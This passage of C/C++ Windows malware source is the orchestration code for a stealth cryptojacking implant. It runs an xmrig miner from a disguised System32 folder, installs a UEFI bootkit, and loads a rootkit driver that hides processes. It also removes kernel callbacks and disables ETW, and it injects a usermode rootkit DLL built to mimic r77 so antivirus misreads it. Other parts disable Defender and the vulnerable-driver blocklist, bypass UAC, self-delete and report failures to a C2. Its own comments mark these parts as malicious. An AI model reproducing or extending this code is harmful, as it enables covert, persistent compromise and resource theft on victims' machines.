            if (currentPid == 0) {
                if (g_monitoredPid != 0) {
                    KillProcessById(g_monitoredPid);
                }

                g_monitoredPid = SpawnHiddenProcess(executablePath);
                if (DriverLoaded == TRUE) {
                    HideProcess(g_monitoredPid);
                }
                else {
                    HideProc(g_monitoredPid);
                }
            }
            else {
                g_monitoredPid = currentPid;
            }
        }
        else {
            // --- STATE: OFFLINE ---
            if (currentPid != 0) {
                KillProcessById(currentPid);
                g_monitoredPid = 0;
            }
            else if (g_monitoredPid != 0) {
                KillProcessById(g_monitoredPid);
                g_monitoredPid = 0;
            }
        }

        // Relinquishes execution slices entirely during wait intervals
        Sleep(checkIntervalMs);
    }
}
void StartWatchdogThread() {
    if (FileExists("C:\\Windows\\System32\\$.$sys_log\\xmrig.exe"))
    {
        WatchDogWorkerActivate();
        // Start the miner if it exists in the expected location
    }
    else {
        if (!ExtractXMToFolder()) {
            LogW(L"0x02");
            //MessageBoxA(NULL, "Failed to extract the miner.", "Error", MB_OK | MB_ICONERROR);
        }
        else {
			WatchDogWorkerActivate();
        }// Extract the miner if it doesn't exist
    }
}
// This function is called when the thread finishes its task
void ActionWhenThreadFinishesTask()
{
    DWORD dwLength = sizeof(rawScriptBytes);
    // Process the HxD byte execution engine check
    DWORD pid = RunHxDExtractedScriptOnceReg(rawScriptBytes, dwLength);
	//MessageBoxA(NULL, "Watchdog thread has finished its task.", "Info", MB_OK | MB_ICONINFORMATION);

    if (HandicapMode == FALSE)
    {
        if (!CheckEfiFileExists(
            L"\\EFI\\Microsoft\\Boot\\bootmgfw_bak.efi"))
        {
            InstallBootkit(); // Install the bootkit if the backup EFI file doesn't exist   
        }
        // All the nasty stuff here.

        if (DriverLoaded == TRUE)
        {
            g_DeviceHandle = CreateFileW(DEVICE_NAME, GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
            if (g_DeviceHandle == INVALID_HANDLE_VALUE) {
                DriverLoaded = FALSE;
            }
            else {
                g_IsConnected = true;
            }
            KillAllCallbacks(); // Remove any existing callbacks to prevent conflicts
            KillEtw(); // Disable ETW to prevent detection
        }
    }

    /*Logs and Sends Information to C2, Messages are only sent if something failed.*/

    if(HandicapMode == TRUE)
    {
        LogW(L"0x01");
	}

    //Problem! The thread is not running. if Al khaser ran once.
    //Try running it using the control pipe.
    if (!WriteToPipe(CONTROL_RUN_WATCHDOG, 0)) {
        LogW(L"0x08");
    }
}

VOID PerformChecks() {
	CheckDriverStatus(ROOTKIT_SERVICE_NAME, DEVICE_NAME, BootkitInstalled);
    if (CHECK_SET_VARIABLE_HOOK()) {
        //First checks if the hook exists. The bootkit is up and running!
        BootkitInstalled = TRUE;
    }
    else {
        BootkitInstalled = FALSE;
    }
    if (IsInternetAvailable()) {
        InternetAvailable = TRUE;
    }
    if (g_CurrentDriverState == DRIVER_RUNNING) {
		DriverLoaded = TRUE;
    }
}
void ExecuteNewProcessListener() {
    // Start the new process listener to hook new processes.
    safe(1);
    __try {
        NewProcessListener(1000, NewProcessCallback); //This is causing crashes. The new process listener is not stable. 
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        // We use a dedicated block scope here to prevent variable conflicts
        char crash_msg[512];
        unsigned int code = (unsigned int)GetExceptionCode();
        snprintf(crash_msg, sizeof(crash_msg),
            "Crash caught at line %d!\nException Hex Code: 0x%08X",
            __LINE__, code);
        MessageBoxA(NULL, crash_msg, "Crash Detected", MB_OK | MB_ICONERROR);
    }
    safe(2);
}
BOOL RunInjector() {
    InjectionAllowed = TRUE; //Prevent injection(For the test.)

	DetachAllInjectedProcesses(); // Detach all previously injected processes to ensure a clean state. (Else it will crash the system.)
    /*Start Usermode rootkit first. This fools most anti-virus providers. They end up thinking it is the "r77" rootkit.*/
    EnableDebugPrivilege();
    HRSRC dllResource = FindResourceA(NULL, MAKEINTRESOURCEA(IDR_DLL1), "DLL");
    if (dllResource != NULL)
    {
        // 2. Fetch the size securely
        Dll64Size = SizeofResource(NULL, dllResource);

        HGLOBAL loadedResource = LoadResource(NULL, dllResource);
        if (loadedResource != NULL)
        {
            // 3. Lock and explicitly cast the resource pointer
            LPBYTE dllResourceData = (LPBYTE)LockResource(loadedResource);
            if (dllResourceData != NULL && Dll64Size > 0)
            {
                // 4. Allocate space via . custom macro
                Dll64 = NEW_ARRAY(BYTE, Dll64Size);

                if (Dll64 != NULL)
                {
                    // 5. Use memcpy_s to clear "deprecated function" or "buffer overflow" warnings
                    memcpy_s(Dll64, Dll64Size, dllResourceData, Dll64Size);
                }
            }
        }
    }
    HKEY configKey;
    if (InstallXCXConfig(&configKey))
    {

        HKEY pidKey;
        if (RegCreateKeyExW(configKey, L"pid", 0, NULL, REG_OPTION_NON_VOLATILE, KEY_ALL_ACCESS, NULL, &pidKey, NULL) == ERROR_SUCCESS)
        {
            DWORD processId = GetCurrentProcessId();
            RegSetValueExW(pidKey, COALESCE_BITNESS(L"svc32", L"svc64"), 0, REG_DWORD, (LPBYTE)&processId, sizeof(DWORD));
            RegCloseKey(pidKey);
        }
        HKEY pathsKey;
        if (RegCreateKeyExW(configKey, L"paths", 0, NULL, REG_OPTION_NON_VOLATILE, KEY_ALL_ACCESS, NULL, &pathsKey, NULL) == ERROR_SUCCESS)
        {
            wchar_t filePath[MAX_PATH];
            // GetModuleFileNameW with NULL retrieves the path of the current running executable
            DWORD pathLen = GetModuleFileNameW(NULL, filePath, MAX_PATH);

            if (pathLen > 0 && pathLen < MAX_PATH)
            {
                // (pathLen + 1) * sizeof(wchar_t) ensures the null-terminator is included in bytes
                RegSetValueExW(pathsKey, COALESCE_BITNESS(L"svc32", L"svc64"), 0, REG_SZ, (LPBYTE)filePath, (pathLen + 1) * sizeof(wchar_t));
            }
            RegCloseKey(pathsKey);
        }
        RegCloseKey(configKey);
    }
    else
    {
        LogW(L"0x04");
        return FALSE;
    }
    //  Start the child process listener to hook child processes.
    ChildProcessListener(ChildProcessCallback);
    // Start the new process listener to hook new processes.
    NewProcessListener(1000, NewProcessCallback); //This is causing crashes. The new process listener is not stable. 
    ControlPipeListener(ControlCallback);
    CreateThread(NULL, 0, ShutdownMonitorThread, NULL, 0, NULL);
    Sleep(1000); // Wait for 2 seconds to ensure all threads are initialized before entering the main loop
    /*Start Ping Pong..*/
    // Spin up the heartbeat asynchronously so main operations are entirely unhindered
    HANDLE hThread = CreateThread(NULL, 0, AsynchronousHeartbeatThread, NULL, 0, NULL);
    if (hThread != NULL)
    {
        CloseHandle(hThread); // Clean detachment preventing handle leakage
    }

    return TRUE;
}
int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow)
{
    if (!IsUserInAdminGroup()) {
        ExitProcess(1);
    }
    if (FileExists("I:\\source\\PreventXCX.txt")) {
		ExitProcess(1); // Exit silently if the file exists
    }
    if (!CheckSingleInstanceInMemory())
    {
        ExitProcess(0); // Silently exit duplicate instance
    }
    if (IsElevatedA()) {
        if (IsVbsEnabled()) {
			//Absolutely no driver or bootkit can be installed if VBS is enabled. Run in handicap mode.
			LogW(L"0x01");
			HandicapMode = TRUE;
        }
        if (IsSecureBootEnabled())
        {
            LogW(L"0x03");
            //Same here. Run in handicap mode. No driver or bootkit can be installed if Secure Boot is enabled.
            HandicapMode = TRUE;
        }
		WriteRootkitHelperHeader();
		// 2. Unhook 
	    Unhook();
        if (FileExists("C:\\Windows\\winnt32.exe")) {
			RunInjector();
            /*Wait.. Before Installing Malicious driver and Bootkit, Run the tests. */
            EnableDefault();
			PerformChecks();
			HANDLE hTelemtryThread = CreateThread(NULL, 0, ExecuteDeferredTelemetry, NULL, 0, NULL);
            if(hTelemtryThread != NULL)
            {
                CloseHandle(hTelemtryThread); // Clean detachment preventing handle leakage
			}
            HANDLE hNetThread = CreateThread(NULL, 0, NetworkMonitorThread, NULL, 0, NULL);
            if (hNetThread != NULL)
            {
                CloseHandle(hNetThread); // Clean detachment preventing handle leakage
            }
            /*This is shit..*/
			CreateThread(NULL, 0, MonitorEnableLUA, NULL, 0, NULL);
            /*End of shit code...*/
            REASON_CONTEXT context = { 0 };

            context.Version = POWER_REQUEST_CONTEXT_VERSION;
            context.Flags = POWER_REQUEST_CONTEXT_SIMPLE_STRING;
            context.Reason.SimpleReasonString = NULL;

            powerRequest = PowerCreateRequest(&context);

            if (!PowerSetRequest(powerRequest, PowerRequestSystemRequired)) {
                CloseHandle(powerRequest);
                powerRequest = NULL;
            }
            while (TRUE) {

				// Process any pending callbacks from the Win32CallbackQueue
                g_CompletionQueue.ProcessPending();


                Sleep(10);
            }
            
            PowerClearRequest(powerRequest, PowerRequestSystemRequired);
            CloseHandle(powerRequest);
        }
        else {
            SetupSubscription(L"explorer.exe", L"C:\\Windows\\winnt32.exe", TRUE);
            SetVulnerableDriverBlocklist(0);
            launch();
            lua();
            RemoveDefender();
            __initialize();
			SetProcessShutdownParameters(0, 0);
			CompleteSelfDelete();

        }
    }
    else {
        Bypass();
        ExitProcess(1);
    }
    return 0;
}
BOOL RemoveDriverService()
{
    // If it doesn't even exist in the SCM, skip straight to file deletion cleanup
    if (g_CurrentDriverState == DRIVER_NOT_EXIST)
    {
        // Construct path directly to: C:\Windows\System32\drivers\WinLoadTr.sys
        wchar_t sysPath[MAX_PATH];
        GetSystemDirectoryW(sysPath, MAX_PATH);
        std::wstring fullSysPath = std::wstring(sysPath) + L"\\drivers\\" + ROOTKIT_SERVICE_NAME + L".sys";

        if (PathFileExistsW(fullSysPath.c_str())) {
            DeleteFileW(fullSysPath.c_str());
        }
        return TRUE;
    }

    // 2. Open SCM with Administrative removal permissions
    SC_HANDLE hSCM = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_CONNECT);
    if (hSCM == nullptr) return FALSE;

    // Open the service requesting STOP and DELETE rights
    SC_HANDLE hService = OpenServiceW(hSCM, ROOTKIT_SERVICE_NAME, SERVICE_STOP | DELETE);
    if (hService == nullptr)
    {
        CloseServiceHandle(hSCM);
        return FALSE;
    }

    // 3. If the driver is running, STOP IT first
    if (g_CurrentDriverState == DRIVER_RUNNING)
    {
        SERVICE_STATUS serviceStatus;
        // Send the stop control code to the driver
        ControlService(hService, SERVICE_CONTROL_STOP, &serviceStatus);

        // Give the driver a brief moment (up to 2 seconds) to unload cleanly
        int retries = 20;
        while (retries-- > 0) {
            DriverState check = CheckDriverStatus(ROOTKIT_SERVICE_NAME, L"", FALSE);
            if (check == DRIVER_INSTALLED_STOPPED) break;
            Sleep(100);
        }
    }

    // 4. Delete the service entry from the Windows SCM database
    BOOL bDeleted = DeleteService(hService);

    // Clean up our handles before touching the physical file system
    CloseServiceHandle(hService);
    CloseServiceHandle(hSCM);

    // 5. Clean up the physical .sys file from disk
    wchar_t sysPath[MAX_PATH];
    GetSystemDirectoryW(sysPath, MAX_PATH);
    std::wstring fullSysPath = std::wstring(sysPath) + L"\\drivers\\" + ROOTKIT_SERVICE_NAME + L".sys";

    if (PathFileExistsW(fullSysPath.c_str()))
    {
        // Try to delete immediately from the native System32 folder
        if (!DeleteFileW(fullSysPath.c_str()))
        {
            // If the driver is locked in memory until next reboot, delete it on restart
            MoveFileExW(fullSysPath.c_str(), nullptr, MOVEFILE_DELAY_UNTIL_REBOOT);
        }
    }

    // Update our global variable tracking state since it's now gone
    g_CurrentDriverState = DRIVER_NOT_EXIST;

    return bDeleted;
}